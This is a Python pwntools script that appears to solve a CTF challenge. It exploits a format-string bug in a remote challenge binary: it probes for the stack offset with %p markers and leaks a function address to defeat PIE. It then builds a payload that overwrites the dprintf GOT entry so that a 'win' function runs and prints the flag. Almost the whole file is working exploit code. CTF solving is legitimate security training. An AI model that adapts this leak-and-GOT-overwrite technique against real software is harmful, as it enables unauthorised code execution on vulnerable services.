#!/usr/bin/env python3
import re
import sys
from pathlib import Path

from pwn import ELF, context, fmtstr_payload, remote

context.arch = "amd64"
context.os = "linux"
context.log_level = "error"

FMT_OFFSET = 70
FLAG_RE = re.compile(rb"RAMADHANCTF\{[^}]+\}")


def load_offsets() -> tuple[int, int]:
    base = Path(__file__).resolve().parent.parent
    candidates = [base / "dist" / "chall", base / "chall"]
    for path in candidates:
        if path.exists():
            elf = ELF(str(path), checksec=False)
            return elf.symbols["win"], elf.got["dprintf"]
    return 0x1310, 0x4050


def detect_fmt_offset(host: str, port: int, max_idx: int = 140) -> int:
    io = remote(host, port, timeout=5)
    io.recvuntil(b"nama lu siapa?\n")
    io.sendline(b"x")
    io.recvuntil(b"curhat terakhir:\n")

    probe = b"AAAABBBB." + b".".join(f"%{i}$p".encode() for i in range(1, max_idx + 1))
    io.sendline(probe)
    data = io.recvall(timeout=3)
    io.close()

    first_line = data.split(b"\n", 1)[0]
    vals = first_line.split(b".")[1:]
    for i, v in enumerate(vals, 1):
        if v.strip() == b"0x4242424241414141":
            return i
    return FMT_OFFSET


def main() -> int:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 432

    win_off, dprintf_got_off = load_offsets()
    fmt_offset = detect_fmt_offset(host, port)
    io = remote(host, port, timeout=5)

    io.recvuntil(b"nama lu siapa?\n")
    io.sendline(b"%1$p")

    io.recvuntil(b"catat nama dulu ya:\n")
    leak_line = io.recvline().strip()
    leak_win = int(leak_line, 16)

    pie_base = leak_win - win_off
    dprintf_got = pie_base + dprintf_got_off

    payload = fmtstr_payload(fmt_offset, {dprintf_got: leak_win}, write_size="short")

    io.recvuntil(b"curhat terakhir:\n")
    io.sendline(payload)

    data = io.recvall(timeout=4)
    io.close()

    m = FLAG_RE.search(data)
    if not m:
        print("FLAG_NOT_FOUND")
        return 1

    print(m.group(0).decode())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
